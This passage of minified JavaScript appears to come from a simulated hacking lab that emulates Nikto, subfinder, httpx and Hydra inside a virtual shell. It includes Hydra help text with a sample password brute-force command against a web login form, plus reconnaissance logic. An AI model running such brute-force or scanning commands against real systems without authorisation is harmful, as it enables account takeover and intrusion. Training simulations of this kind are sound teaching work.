a=x.cert,r=(a.san??[]).concat(a.cn);r.some(l=>l===p.hostname||l?.startsWith("*.")&&p.hostname.split(".").slice(1).join(".")===l.slice(2))||H("999993",`/: Hostname '${p.hostname}' does not match certificate's names: ${[...new Set(r)].join(", ")}.`,"https://cwe.mitre.org/data/definitions/297.html",x),r.some(l=>l?.startsWith("*."))&&H("999992",`/: Server is using a wildcard certificate: ${r.find(l=>l.startsWith("*."))}.`,"https://en.wikipedia.org/wiki/Wildcard_certificate",x),a.to<e.sh.now()&&H("999994","/: The certificate has expired.","",x)}let w=await Z("/","OPTIONS"),A=w.ok?w.headers.get("allow"):null;if(A){H("999990",`OPTIONS: Allowed HTTP Methods: ${A}.`,"",w);for(let[a,r]of[["PUT","method could allow clients to save files on the web server"],["DELETE","may allow clients to remove files on the web server"],["TRACE","is active, which may show headers that a proxy adds"]])new RegExp(`\\b${a}\\b`).test(A)&&H("400000",`HTTP method ('Allow' Header): '${a}' ${r}.`,"",w)}let j=await Z("/","TRACE",{headers:[["X-Nikto","trace-test"]]});j.ok&&j.status===200&&/trace-test/.test(j.text)&&H("999972",`${P}/: HTTP TRACE method is active which suggests the host is vulnerable to XST.`,"https://owasp.org/www-community/attacks/Cross_Site_Tracing",j);let D=await Z("/robots.txt");if(E(D)&&/^\s*(user-agent|disallow|allow)\s*:/im.test(D.text)){let a=[...new Set([...D.text.matchAll(/^\s*(?:dis)?allow\s*:\s*(\S+)/gim)].map(r=>r[1]).filter(r=>r!=="/"&&r[0]==="/"))];for(let r of a.slice(0,40)){if(/[*$]/.test(r))continue;let l=await y.send({url:m+r});l.ok&&(E(l)||l.status>=300&&l.status<400)&&H("999997",`/robots.txt: Entry '${r}' is returned a non-forbidden or redirect HTTP code (${l.status}).`,"https://portswigger.net/kb/issues/00600600_robots-txt-file",l)}a.length&&H("999996",`/robots.txt: contains ${a.length} ${a.length===1?"entry":"entries"} which should be manually viewed.`,Zs.replace("Web/HTTP/","Glossary/Robots.txt"),D)}let ue=s.tuning,re=a=>!ue||(/^x/i.test(ue)?!ue.includes(a):ue.includes(a)),G=()=>N!==null&&y.elapsed>N,te=0,L=new Set,K=new Set,d=async a=>{let r=await Z(a);if(r.ok){if(r.status===401&&r.headers.get("www-authenticate")&&!Y.has("auth"+a)){let f=/realm="([^"]*)"/i.exec(r.headers.get("www-authenticate"))?.[1]??"";Y.add("auth"+a),_.has("4")&&q(`+ ${P}${a} - Requires Authentication for realm '${f}'`)}_.has("1")&&r.status>=300&&r.status<400&&q(`+ ${P}${a} - Redirects (${r.status}) to ${r.headers.get("location")}`),_.has("3")&&r.status===200&&q(`+ ${P}${a} - 200/OK Response could be ${ut(a).pick(["interesting","worth a look"])}`),J(r,P+a);let l=r.headers.get("location");r.status===301&&l&&Ve(m+P+a,l)===m+P+a+"/"&&K.add(a+"/")}return r};for(let[a,r,l,f,g,z]of ta){if(!re(r)||G())continue;let W=L.has(l)?null:await d(l);L.add(l);let le=W??await Z(l);E(le)&&(f===!0||f.test(le.text))&&(F(a.replace(/b$/,""),l,g,z,le),te++)}for(let a of sa){if(!re("1")||G())break;if(L.has(a))continue;L.add(a);let r=await d(a);E(r)&&(/<title>Index of \//i.test(r.text)?F("003000",a,"Directory indexing found.","http://projects.webappsec.org/w/page/13246922/Directory%20Indexing",r):/\.(zip|gz|sql|csv|log)$|_log$/.test(a)?F("740001",a,"Potentially interesting backup/cert file found.","https://cwe.mitre.org/data/definitions/530.html",r):F("001500",a,"This might be interesting.","",r),te++)}for(let a of[...$n,...Mo,...Ho]){let r="/"+a;if(L.has(r)||!re("1"))continue;if(G())break;L.add(r);let l=await d(r);E(l)&&/\.(zip|tar|gz|tgz|sql|bak|old|7z|rar|swp)$|~$/.test(r)&&F("740001",r,"Potentially interesting backup/cert file found.","https://cwe.mitre.org/data/definitions/530.html",l)}for(let a of[...K].slice(0,30)){if(G())break;let r=await Z(a);E(r)&&/<title>Index of \//i.test(r.text)&&F("003000",a,"Directory indexing found.","http://projects.webappsec.org/w/page/13246922/Directory%20Indexing",r)}G()&&q(`+ ERROR: Host maximum execution time of ${Math.round(N/1e3)} seconds reached`);let T=e.sh.now();if(q(`+ ${y.n} requests: ${y.errors} errors and ${i.length} items reported on the remote host
+ End Time:           ${U(T)} (${Math.max(1,Math.round((T-C)/1e3))} seconds)
${Us}
+ 1 host(s) tested`),s.output){let a=(s.format??/\.(\w+)$/.exec(s.output)?.[1]??"txt").toLowerCase(),r=f=>String(f).replace(/[&<>"]/g,g=>`&#${g.charCodeAt(0)};`),l=f=>`"${String(f).replace(/"/g,'""')}"`;Ie(e,s.output,a==="json"?JSON.stringify([{host:p.hostname,ip:x.ip,port:String(p.port),banner:X??"",vulnerabilities:i.map(f=>({id:f.id,references:f.link??"",method:f.method,url:Oe(f.url)?.path??"/",msg:f.msg}))}],null,2)+`
`:a==="csv"?[l("Nikto - v2.6.1/"),...i.map(f=>[p.hostname,x.ip,p.port,f.link??"",f.method,Oe(f.url)?.path??"/",f.msg].map(l).join(","))].join(`
`)+`
`:/^html?$/.test(a)?`<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Nikto Report</title></head><body><h1>${r(p.hostname)} (${r(x.ip)}) port ${p.port}</h1><table>${i.map(f=>`<tr><td>${r(f.id)}</td><td>${r(f.msg)}</td><td>${r(f.link??"")}</td></tr>`).join(`
`)}</table></body></html>
`:h)}return e.sh.note("nikto",i.length),0}var Tn=e=>e.sh.net.web?.m?.arsenal??{},rs=(e,t,s="INF",n=He.blu)=>e.err(`${e.tty?`[${n}${s}${He.r}]`:`[${s}]`} ${t}
`);function na(e){let t=e.sh.net.web,s=[],n=912e7;for(let o of t?.sites??[]){let u=o.cert;!u||!/^(inter|root)$/.test(u.by)||s.push({id:++n,names:[...new Set([u.cn,...u.san??[]])].filter(Boolean),from:u.from,to:u.to,issuer:u.issuer?.cn??"Lighthouse R3"})}for(let o of Tn(e).certs??[])s.push({id:++n,names:[o.names].flat(),from:Date.parse(o.from??"2025-01-01"),to:Date.parse(o.to??"2026-01-01"),issuer:o.issuer??"Lighthouse R3"});return s}function oa(e,t){let s=t.toLowerCase(),n={},o=(i,h)=>{h=h.toLowerCase().replace(/^\*\./,""),(h===s||h.endsWith("."+s))&&(n[i]??=new Set).add(h)};for(let i of na(e))for(let h of i.names)o("crtsh",h);let u=Tn(e).passive??{};for(let[i,h]of Object.entries(u))if(s===i||s.endsWith("."+i)||i.endsWith("."+s))if(Array.isArray(h))for(let q of h)o("dnsdumpster",q.includes(".")?q:`${q}.${i}`);else for(let[q,p]of Object.entries(h))for(let S of p)o(q,S.includes(".")?S:`${S}.${i}`);for(let i of Tn(e).archive??[]){let h=Oe(typeof i=="string"?i:i.url);h&&o("waybackarchive",h.hostname)}return n}var qs=["alienvault","anubis","certspotter","commoncrawl","crtsh","digitorus","dnsdumpster","hackertarget","rapiddns","sitedossier","waybackarchive"];async function Cr(e){let t={d:"many",domain:"many",dL:"str",list:"str",s:"str",sources:"str",es:"str",recursive:"bool",all:"bool",m:"str",f:"str",o:"str",output:"str",oJ:"bool",json:"bool",oI:"bool",ip:"bool",cs:"bool",nW:"bool",active:"bool",silent:"bool",version:"bool",v:"bool",nc:"bool","no-color":"bool",ls:"bool",stats:"bool",timeout:"int",t:"int",rl:"int",duc:"bool",proxy:"str",h:"bool",help:"bool","max-time":"int"},{o:s}=Ct(e.args,t,{code:1});if(s.version)return rs(e,"Current Version: v2.10.1"),0;if(s.h||s.help)return e.out(`Subfinder is a subdomain discovery tool that discovers subdomains for websites by using passive online sources.

Usage:
  subfinder [flags]

Flags:
INPUT:
   -d, -domain string[]  domains to find subdomains for
   -dL, -list string     file containing list of domains for subdomain discovery

SOURCE:
   -s, -sources string[]  specific sources to use for discovery (-s crtsh,hackertarget). Use -ls to display all available sources.
   -all                   use all sources for enumeration (slow)
   -es string[]           sources to exclude from enumeration

FILTER:
   -m, -match string[]    subdomain or list of subdomain to match
   -f, -filter string[]   subdomain or list of subdomain to filter

OUTPUT:
   -o, -output string  file to write output to
   -oJ, -json          write output in JSONL format
   -cs                 include all sources in the output (-json only)
   -oI, -ip            include host IP in output (-active only)

CONFIGURATION:
   -nW, -active        display active subdomains only

DEBUG:
   -silent             show only subdomains in output
   -v                  show verbose output
   -ls                 list all available sources
   -stats              report source statistics
   -version            show version of subfinder
`),0;if(s.ls)return rs(e,`Current list of available sources. [${qs.length}]`),e.out(qs.join(`
`)+`
`),0;let n=[...s.d??[],...s.domain??[]].flatMap(S=>S.split(",")),o=s.dL??s.list;if(o){let S=xe(e,o);if(S===null)return e.err(`[FTL] Program exiting: open ${o}: ${tt(e,o)}
`),1;n.push(...Pe(S))}if(!n.length&&e.stdin&&(n=Pe(e.stdin)),n=[...new Set(n.map(S=>S.trim().toLowerCase().replace(/^https?:\/\//,"").replace(/[/:].*$/,"")).filter(Boolean))],!n.length)return e.err(`[FTL] Program exiting: no input list provided
`),1;let u=(s.s??s.sources)?.split(","),i=new Set((s.es??"").split(","));if(u){for(let S of u)if(!qs.includes(S)&&!Object.values(Tn(e).passive??{}).some(m=>S in m))return e.err(`[FTL] Program exiting: invalid source name ${S}. Use -ls to see the list
`),1}let h=s.silent,q=[];h||(rs(e,"Current subfinder version v2.10.1 (latest)"),rs(e,`Loading provider config from ${e.who.home}/.config/subfinder/provider-config.yaml`));for(let S of n){h||rs(e,`Enumerating subdomains for ${S}`),await e.wait(e.term?.erase?900:0);let m=oa(e,S),P=new Map;for(let N of[...qs,...Object.keys(m).filter(Z=>!qs.includes(Z))])if(!(u&&!u.includes(N)||i.has(N)))for(let Z of m[N]??[])Z!==S&&(s.v&&e.err(`[${N}] ${Z}
`),P.set(Z,[...P.get(Z)??[],N]));let O=N=>N.split(",").map(Z=>new RegExp("^"+Z.replace(/[.+^${}()|[\]\\]/g,"\\$&").replace(/\*/g,".*")+"$")),y=[...P.keys()];s.m&&(y=y.filter(N=>O(s.m).some(Z=>Z.test(N)))),s.f&&(y=y.filter(N=>!O(s.f).some(Z=>Z.test(N))));let C=s.nW||s.active;C&&(y=y.filter(N=>ns(e,N)?.a.length));for(let N of y){let Z=s.oJ||s.json?JSON.stringify({host:N,input:S,...s.cs?{sources:P.get(N)}:{source:P.get(N)[0]},...C&&(s.oI||s.ip)?{ip:ns(e,N).a[0]}:{}}):C&&(s.oI||s.ip)?`${N},${ns(e,N).a[0]},${P.get(N)[0]}`:N;e.out(Z+`
`),q.push(Z)}s.stats&&(rs(e,`Printing source statistics
`),e.err(`
 Source               Duration      Results     Errors
${"─".repeat(54)}
${qs.filter(N=>(!u||u.includes(N))&&m[N]).map(N=>` ${N.padEnd(20)} ${"412ms".padEnd(12)} ${String(m[N].size).padStart(8)} ${"0".padStart(10)}`).join(`
`)}

`)),h||rs(e,`Found ${y.length} subdomains for ${S} in ${1+S.length%3} seconds ${212+S.length*17} milliseconds`),e.sh.note("subfinder",S)}let p=s.o??s.output;return p&&Ie(e,p,q.map(S=>S+`
`).join("")),0}async function jr(e){let t="sc status-code cl content-length ct content-type location favicon rt response-time lc line-count wc word-count title server web-server td tech-detect method ip cname cdn probe fr follow-redirects fhr follow-host-redirects silent v verbose json j csv nc no-color version stats follow-host-redirects no-fallback nf no-fallback-scheme nfs h help include-response irr include-chain vhost tls-probe http2 pa probe-all-ips".split(" "),s={...Object.fromEntries(t.map(c=>[c,"bool"])),u:"many",target:"many",l:"str",list:"str",hash:"str",mc:"str","match-code":"str",fc:"str","filter-code":"str",ml:"str",fl:"str",ms:"many","match-string":"many",fs:"many","filter-string":"many",mr:"many","match-regex":"many",fe:"many","filter-regex":"many",er:"many","extract-regex":"many",path:"str",p:"str",ports:"str",x:"str",H:"many",header:"many",body:"str","http-proxy":"str",proxy:"str",t:"int",threads:"int",rl:"int","rate-limit":"int",timeout:"int",retries:"int",o:"str",output:"str",bp:"bool",duc:"bool"},{o:n}=Ct(e.args,s,{code:1}),o=(...c)=>c.some(v=>n[v]);if(n.version)return rs(e,"Current Version: v1.13.1"),0;if(o("h","help"))return e.out(`httpx is a fast and multi-purpose HTTP toolkit that allows running multiple probes using the retryablehttp library.

Usage:
  httpx [flags]

Flags:
INPUT:
   -l, -list string      input file containing list of hosts to process
   -u, -target string[]  input target host(s) to probe

PROBES:
   -sc, -status-code     display response status-code
   -cl, -content-length  display response content-length
   -ct, -content-type    display response content-type
   -location             display response redirect location
   -favicon              display a hash of '/favicon.ico'
   -hash string          display response body hash (md5)
   -rt, -response-time   display response time
   -lc, -line-count      display response body line count
   -wc, -word-count      display response body word count
   -title                display page title
   -server, -web-server  display server name
   -td, -tech-detect     display technology in use
   -method               display http request method
   -ip                   display host ip
   -cname                display host cname
   -probe                display probe status

MATCHERS:
   -mc, -match-code string      match response with specified status code (-mc 200,302)
   -ms, -match-string string[]  match response with specified string (-ms admin)
   -mr, -match-regex string[]   match response with specified regex (-mr admin)

EXTRACTOR:
   -er, -extract-regex string[]  display response content with matched regex

FILTERS:
   -fc, -filter-code string      filter response with specified status code (-fc 403,401)
   -fs, -filter-string string[]  filter response with specified string (-fs admin)
   -fe, -filter-regex string[]   filter response with specified regex (-fe admin)

RATE-LIMIT:
   -t, -threads int     number of threads to use (default 50)
   -rl, -rate-limit int  maximum requests to send per second (default 150)

MISCELLANEOUS:
   -p, -ports string[]  ports to probe (e.g 80,443,8000-8100)
   -path string         path or list of paths to probe (comma-separated, file)

OUTPUT:
   -o, -output string   file to write output results
   -csv, -json          store output in csv or JSONL(ines) format

CONFIGURATIONS:
   -H, -header string[]     custom http headers to send with request
   -http-proxy string       proxy to use (eg http://127.0.0.1:8118)
   -fr, -follow-redirects   follow http redirects
   -x string                request methods to probe, use 'all' to probe all HTTP methods
   -body string             post body to include in http request

DEBUG:
   -silent   silent mode
   -version  display httpx version
`),0;let u=[...n.u??[],...n.target??[]].flatMap(c=>c.split(",")),i=n.l??n.list;if(i){let c=xe(e,i);if(c===null)return e.err(`[FTL] Could not create runner: file '${i}' does not exist
`),1;u.push(...Pe(c))}e.stdin&&u.push(...Pe(e.stdin));let h=[...new Set(u.map(c=>c.trim()).filter(Boolean))];if(!h.length)return e.err(`[FTL] Could not validate options: No input provided
`),1;n.silent||(e.err(`
		httpx

`),rs(e,"Current httpx version v1.13.1 (latest)"));let q=[...n.H??[],...n.header??[]].map(c=>{let v=c.indexOf(":");return[c.slice(0,v<0?void 0:v).trim(),v<0?"":c.slice(v+1).trim()]}),p=new Ye(e,{via:"httpx",ua:"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",proxy:n["http-proxy"]??n.proxy,insecure:!0,timeout:n.timeout??10,threads:n.t??n.threads??50,rate:n.rl??n["rate-limit"]??150,extra:q}),S=(...c)=>{let v=c.map(I=>n[I]).find(I=>I!==void 0);if(v===void 0)return null;let E=Vs(v);if(!E)throw new ye(`[FTL] Could not validate options: invalid value for code option: ${v}`,1);return E},m=S("mc","match-code"),P=S("fc","filter-code"),O=S("ml"),y=S("fl"),C=(...c)=>c.flatMap(v=>n[v]??[]),N=C("ms","match-string"),Z=C("fs","filter-string"),_=C("mr","match-regex").map(c=>at(c)),x=C("fe","filter-regex").map(c=>at(c)),U=C("er","extract-regex").map(c=>at(c,"g"));if([..._,...x,...U].includes(null))throw new ye("[FTL] Could not validate options: invalid value for regex",1);let X=[""];if(n.path){let c=e.vfs.exists(e.abs(n.path))&&!n.path.startsWith("/")?xe(e,n.path):n.path.startsWith("/")&&e.vfs.tryGet(e.abs(n.path))?.t==="f"?xe(e,n.path):null;X=c!==null?Pe(c).filter(Boolean):n.path.split(","),X=X.map(v=>v[0]==="/"?v:"/"+v)}let Y=(n.p??n.ports)?.split(",").flatMap(c=>{let v=/^(?:(https?):)?(\d+)(?:-(\d+))?$/.exec(c.trim());return v?Array.from({length:Math.min(200,(v[3]??v[2])-v[2]+1)},(E,I)=>[v[1],+v[2]+I]):[]}),H=n.x==="all"?["GET","POST","PUT","PATCH","DELETE","HEAD","OPTIONS","TRACE"]:[n.x?.toUpperCase()??(n.body?"POST":"GET")],F=e.tty&&!o("nc","no-color")?He:Object.fromEntries(Object.keys(He).map(c=>[c,""])),V=[],ne=async(c,v)=>o("fr","follow-redirects","fhr","follow-host-redirects")?p.follow({url:c,method:v,body:n.body}):p.send({url:c,method:v,body:n.body}),J=c=>c.replace(/^(https?:\/\/[^/?]+)\/$/,"$1"),ce=o("json","j");n.csv&&e.out(`timestamp,port,url,input,title,scheme,webserver,content_type,method,host,path,time,words,lines,status_code,content_length
`);for(let c of h){let v=/^(https?):\/\//i.exec(c),E=c.replace(/^https?:\/\//i,""),I=/^([^/:?]+)(?::(\d+))?(\/.*)?$/.exec(E);if(!I)continue;let b=Y?Y.map(([$,w])=>[$??v?.[1]??null,w]):[[v?.[1]??null,I[2]?+I[2]:null]];for(let[$,w]of b)for(let A of X)for(let j of H){let D=null,ue="";for(let W of $?[$]:w===80?["http","https"]:["https","http"])if(ue=`${W}://${I[1]}${w&&w!=={http:80,https:443}[W]?":"+w:""}${A||I[3]||""}`,D=await ne(ue,j),D.ok&&!(D.status===400&&/plain HTTP request was sent to HTTPS port/.test(D.text)))break;let re=(W,le)=>` [${F[le]}${W}${F.r}]`;if(!D.ok){if(n.probe){let W=`${J(ue)} [FAILED]`;e.out(`${J(ue)} [${F.red}FAILED${F.r}]
`),V.push(W)}continue}let G=D.text;if(m&&!m(D.status)||P?.(D.status)||O&&!O(D.body.length)||y?.(D.body.length)||N.length&&!N.some(W=>G.includes(W))||Z.some(W=>G.includes(W))||_.length&&!_.some(W=>W.test(G))||x.some(W=>W.test(G)))continue;D.keep();let te=Tr(Ps(D)).map(W=>W.name+(W.version?":"+W.version:"")).sort(),L=Os(G)??"",K=D.headers.get("server")??"",d=(D.headers.get("content-type")??"").split(";")[0],T=D.headers.get("location")??"",a=G.split(/\s+/).filter(Boolean).length,r=G===""?0:G.split(`
`).length-(G.endsWith(`
`)?1:0),l=Oe(ue),f=ns(e,l.hostname)?.cname,g=(D.hops??[]).map(W=>W.status);if(ce||n.csv){let W={timestamp:Ze("%Y-%m-%dT%H:%M:%SZ",e.sh.now()),port:String(l.port),url:J(ue),input:c,...T?{location:T}:{},...L?{title:L}:{},scheme:l.scheme,webserver:K,content_type:d,method:j,host:D.ip,path:l.path,time:`${D.ms.toFixed(3)}ms`,a:[D.ip],...f?{cname:[f]}:{},tech:te,words:a,lines:r,status_code:D.status,content_length:D.body.length,failed:!1},le=n.csv?["timestamp","port","url","input","title","scheme","webserver","content_type","method","host","path","time","words","lines","status_code","content_length"].map(ve=>{let k=String(W[ve]??"");return/[",]/.test(k)?`"${k.replace(/"/g,'""')}"`:k}).join(","):JSON.stringify(W);e.out(le+`
`),V.push(le);continue}let z=J(ue);if(n.probe&&(z+=re("SUCCESS","grn")),o("sc","status-code")&&(z+=re([...g,D.status].join(","),D.status<300?"grn":D.status<400?"yel":"red")),n.location&&(z+=re(T,"mag")),n.method&&(z+=re(j,"mag")),o("cl","content-length")&&(z+=re(D.body.length,"mag")),o("ct","content-type")&&(z+=re(d,"mag")),n.title&&L&&(z+=re(L,"cyn")),o("server","web-server")&&K&&(z+=re(K,"mag").replace(F.mag,"").replace(F.r,"")),o("td","tech-detect")&&te.length&&(z+=re(te.join(","),"mag")),n.ip&&(z+=` [${D.ip}]`),n.cname&&f&&(z+=` [${f}]`),o("rt","response-time")&&(z+=` [${D.ms.toFixed(3)}ms]`),o("lc","line-count")&&(z+=re(r,"mag")),o("wc","word-count")&&(z+=re(a,"mag")),n.hash&&(z+=re(mt(G),"mag")),n.favicon){let W=await p.send({url:Ve(ue,"/favicon.ico")});W.ok&&W.status===200&&(z+=re(String(parseInt(No(W.body).slice(0,8),16)|0),"mag"))}o("fr","follow-redirects")&&D.hops?.length&&(z+=re(D.finalURL,"mag"));for(let W of U){let le=[...new Set([...G.matchAll(W)].map(ve=>ve[0]))];le.length&&(z+=re(le.join(","),"mag"))}e.out(z+`
`),V.push(z.replace(/\x1b\[[\d;]*m/g,""))}}let Q=n.o??n.output;return Q&&Ie(e,Q,V.map(c=>c+`
`).join("")),e.sh.note("httpx",V.length),0}var ra=`Hydra v9.5 (simulated) - use it only on systems you have written permission for.

`,ia="adam6500 asterisk cisco cisco-enable cobaltstrike cvs firebird ftp ftps http-proxy icq imap imaps irc ldap2 ldap2s ldap3 memcached mongodb mssql mysql nntp oracle-listener oracle-sid pcanywhere pcnfs pop3 pop3s postgres radmin2 rdp redis rexec rlogin rpcap rsh rtsp s7-300 sip smb smtp smtps smtp-enum snmp socks5 ssh sshkey svn teamspeak telnet telnets vmauthd vnc xmpp".split(" "),Rn=`Syntax: hydra [[[-l LOGIN|-L FILE] [-p PASS|-P FILE]] | [-C FILE]] [-e nsr] [-o FILE] [-t TASKS] [-M FILE] [-w TIME] [-W TIME] [-f] [-s PORT] [-x MIN:MAX:CHARSET] [-c TIME] [-SuvV] [-m MODULE_OPT] [service://server[:PORT][/OPT]]

Options:
  -l LOGIN or -L FILE  login with LOGIN name, or load several logins from FILE
  -p PASS  or -P FILE  try password PASS, or load several passwords from FILE
  -x MIN:MAX:CHARSET   password bruteforce generation, a = small letters, A = big letters, 1 = numbers
  -e nsr    try "n" null password, "s" login as pass and/or "r" reversed login
  -u        loop around users, not passwords
  -C FILE   colon separated "login:pass" format, instead of -L/-P options
  -M FILE   list of servers to attack, one entry per line, ':' to specify port
  -o FILE   write found login/password pairs to FILE instead of stdout
  -b FORMAT specify the format for the -o FILE: text(default), json
  -f / -F   exit when a login/pass pair is found (-M: -f per host, -F global)
  -t TASKS  run TASKS number of connects in parallel per target (default: 16)
  -W TIME   wait time in seconds between connects per thread
  -c TIME   wait time per login attempt over all threads (enforces -t 1)
  -S        perform an SSL connect
  -s PORT   if the service is on a different default port, define it here
  -v / -V   verbose mode / show login+pass for each attempt
  -q        do not print messages about connection errors
  -U        service module usage details
  server    the target: DNS name or IP
  service   the service to crack (see below for supported protocols)

Supported services in this lab: http[s]-{head|get|post} http[s]-{get|post}-form

Example:  hydra -l mary -P /usr/share/wordlists/Passwords/top-100.txt shop.example https-post-form "/login:user=^USER^&pass=^PASS^:F=Wrong password"
`,aa=e=>`Help for module ${e}:
============================================================================
Module ${e} requires the page and the parameters for the web form.

The parameters take three ":" separated values, plus optional values.
(Note: if you need a colon in the option string as value, escape it with "\\:", but do not escape a "\\" with "\\\\".)

Syntax:   <url>:<form parameters>[:<optional>[:<optional>]:<condition string>
First is the page on the server to GET or POST to (URL).
Second is the POST/GET variables (taken from either the browser, proxy, etc.
 with url-encoded (resp. base64-encoded) usernames and passwords being replaced
 in the "^USER^" (resp. "^USER64^") and "^PASS^" (resp. "^PASS64^") placeholders
Third is the string that it checks for an *invalid* login (by default)
 Invalid condition login check can be preceded by "F=", successful condition
 login check must be preceded by "S=".
 The conditional login check is a regular expression, or "302" for a redirect.
The following parameters are optional and are put between the form parameters
 and the condition string:
 (c|C)=/page/uri     to define a different page to gather initial cookies from
 (h|H)=My-Hdr\\: foo   to send a user defined HTTP header with each request
                 ^USER[64]^ and ^PASS[64]^ can also be put into these headers!
 (g|G)=         skip pre-requests - only use this when no pre-cookies are required

Examples:
 "/login.php:user=^USER^&pass=^PASS^:incorrect"
 "/login.php:user=^USER^&pass=^PASS^&mid=123:authlog=.*failed"
 "/:user=^USER&pass=^PASS^:H=X-Token\\: 1:S=302"

`,wt=e=>{throw new ye(`[ERROR] ${e}`,255)},la=e=>{let t=[""];for(let s=0;s<e.length;s++)e[s]==="\\"&&e[s+1]===":"?(t[t.length-1]+=":",s++):e[s]===":"?t.push(""):t[t.length-1]+=e[s];return t},ca={a:"abcdefghijklmnopqrstuvwxyz",A:"ABCDEFGHIJKLMNOPQRSTUVWXYZ",1:"0123456789"};function*ua(e,t,s){for(let n=e;n<=t;n++){let o=Array(n).fill(0);for(;;){yield o.map(i=>s[i]).join("");let u=n-1;for(;u>=0&&++o[u]===s.length;)o[u--]=0;if(u<0)break}}}async function Ir(e){let t="lLpPCMxeotwWcsmbT",s={},n=[],o=e.args;if(e.out(ra),!o.length)return e.out(Rn),255;for(let v=0;v<o.length;v++){let E=o[v];if(E[0]!=="-"||E.length<2){n.push(E);continue}for(let I=1;I<E.length;I++){let b=E[I];if(t.includes(b)){if(s[b]=E.slice(I+1)||o[++v],s[b]===void 0)return e.err(`hydra: option requires an argument -- '${b}'
${Rn}`),255;break}if(!"hUufFvVdqSIRKO46ry".includes(b))return e.err(`hydra: invalid option -- '${b}'
${Rn}`),255;s[b]=!0}}if(s.h)return e.out(Rn),255;s.R&&wt("-R is not simulated here, nothing is stored between two runs");let u,i,h,q=s.s&&parseInt(s.s)||null;if(n.length===1&&/:\/\//.test(n[0])){let v=/^([\w-]+):\/\/(\[[^\]]+\]|[^/:]*)(?::(\d+))?(\/.*)?$/.exec(n[0]);v||wt(`Invalid target definition!
[ERROR] Either you use "www.example.com module [optional-module-parameters]" *or* you use the "module://www.example.com/optional-module-parameters" syntax!`),[,i,u]=v,v[3]&&(q=+v[3]),h=v[4],/form$/.test(i)&&/^\/\//.test(h??"")&&(h=h.slice(1))}else s.M&&n.length>=1?[i,h]=n:n.length>=2?([u,i,h]=n,n.length>3&&wt("Too many arguments. Put the options for the module in quotes.")):s.U&&n.length===1?[i]=n:wt(`Invalid target definition!
[ERROR] Either you use "www.example.com module [optional-module-parameters]" *or* you use the "module://www.example.com/optional-module-parameters" syntax!`);s.m&&(h=s.m);let p=/^(https?)-(head|get|post)(-form)?$/.exec(i??"");if(s.U)return e.out(p?.[3]?aa(i):p?`Help for module ${i}:
============================================================================
Module ${i} requires the page to authenticate.
For example:  "/secret" or "http://bla.com/foo/bar" or "https://test.com:8080/members"

`:`[ERROR] Unknown service: ${i}
`),0;(!p||p[3]&&p[2]==="head")&&wt(ia.includes(i)?`the service ${i} is not simulated here. This lab knows http[s]-{head|get|post} and http[s]-{get|post}-form`:`Unknown service: ${i}`);let S=p[1]==="https"||!!s.S,m=!!p[3];(s.l!==void 0&&s.L||s.p!==void 0&&s.P)&&wt("You can only use -L OR -l, not both".replace("-L OR -l",s.L?"-L OR -l":"-P OR -p")),s.C&&(s.l!==void 0||s.L||s.p!==void 0||s.P)&&wt("Options -L/-P/-l/-p/-e and -C are mutually exclusive");let P=(v,E)=>{let I=xe(e,v);I===null&&wt(`File for ${E} not found: ${v}`);let b=Pe(I).filter($=>$!=="");return b.length||wt(`File for ${E} is empty!`),b},O=[],y=[""],C=[],N=`Hydra (simulated) starting at ${Ze("%Y-%m-%d %H:%M:%S",e.sh.now())}
`;if(e.out(N),s.C)O=P(s.C,"colon file").map(v=>{let E=v.indexOf(":");return E<0&&wt(`Invalid line in colon file (-C), missing colon in line: ${v}`),[v.slice(0,E),v.slice(E+1)]});else{if(s.l===void 0&&!s.L&&wt("I need at least either the -l, -L or -C option to know the login"),s.p===void 0&&!s.P&&!s.x&&!s.e&&wt("I need at least the -e, -p, -P or -x options to have some passwords!"),y=s.L?P(s.L,"logins"):[s.l],s.x){let I=/^(\d+):(\d+):(.+)$/.exec(s.x);(!I||+I[1]<1||+I[2]<+I[1])&&wt("Invalid option -x: use MIN:MAX:CHARSET, for example 4:4:1");let b="";for(let w of I[3])b+=ca[w]??w;b=[...new Set(b)].join("");let $=0;for(let w=+I[1];w<=+I[2];w++)$+=b.length**w;$>2e4&&wt(`definition for password bruteforce (-x) generates more than 20000 passwords (${$}). This lab stops there. A real run at 60 tries a second would take ${Math.round($/60/3600)} hours`),C=[...ua(+I[1],+I[2],b)]}else C=s.P?P(s.P,"passwords"):s.p!==void 0?[s.p]:[];s.e&&/[^nsr]/.test(s.e)&&wt(`unknown mode ${/[^nsr]/.exec(s.e)[0]} for option -e, only supporting "n", "s" and "r"`);let v=I=>[...s.e?.includes("s")?[I]:[],...s.e?.includes("n")?[""]:[],...s.e?.includes("r")?[[...I].reverse().join("")]:[]],E=y.map(I=>[...new Set([...v(I),...C])]);if(s.u){let I=Math.max(...E.map(b=>b.length));for(let b=0;b<I;b++)y.forEach(($,w)=>{b<E[w].length&&O.push([$,E[w][b]])})}else y.forEach((I,b)=>{for(let $ of E[b])O.push([I,$])})}let Z=s.M?P(s.M,"targets"):[u];Z=Z.map(v=>{let E=/^(.*?)(?::(\d+))?$/.exec(v);return[E[1],E[2]?+E[2]:q??(S?443:80)]});let _=null;if(m){h=h??"";let v=la(h);(v.length<3||v.slice(0,3).some(j=>j===""))&&wt(`Wrong syntax, requires three arguments separated by a colon which may not be null: ${h}`);let E=v.slice(2,-1),I=v.at(-1),b=[],$=null,w=!1;for(let j of E){let D=/^([a-zA-Z0-9])=([\s\S]*)$/.exec(j);if(D||wt(`optional parameters must have the format X=value: ${j}`),/^h$/i.test(D[1])){let ue=D[2].indexOf(":");ue<1&&wt("invalid header, use H=Name\\: value"),b.push([D[2].slice(0,ue).trim(),D[2].slice(ue+1).trim()])}else/^c$/i.test(D[1])?$=D[2]:/^g$/i.test(D[1])?w=!0:D[1]!=="1"&&D[1]!=="2"&&wt(`no valid optional parameter type given: ${D[1]}`)}let A=/^([SF])=([\s\S]*)$/.exec(I);_={url:v[0],body:v[1],H:b,ck:$,skip:w,want:A?.[1]==="S",text:A?A[2]:I},/\^(USER|PASS|USER64|PASS64)\^/.test(v[1]+v[0]+b.flat().join())||e.out(`[WARNING] the form has neither ^USER^ nor ^PASS^, every try will be the same
`)}let x=O.length,U=s.c?1:Math.max(1,Math.min(64,+(s.t??16)||16)),X=Math.min(U,x);U===1&&s.c&&e.out(`[INFORMATION] -c enforces -t 1
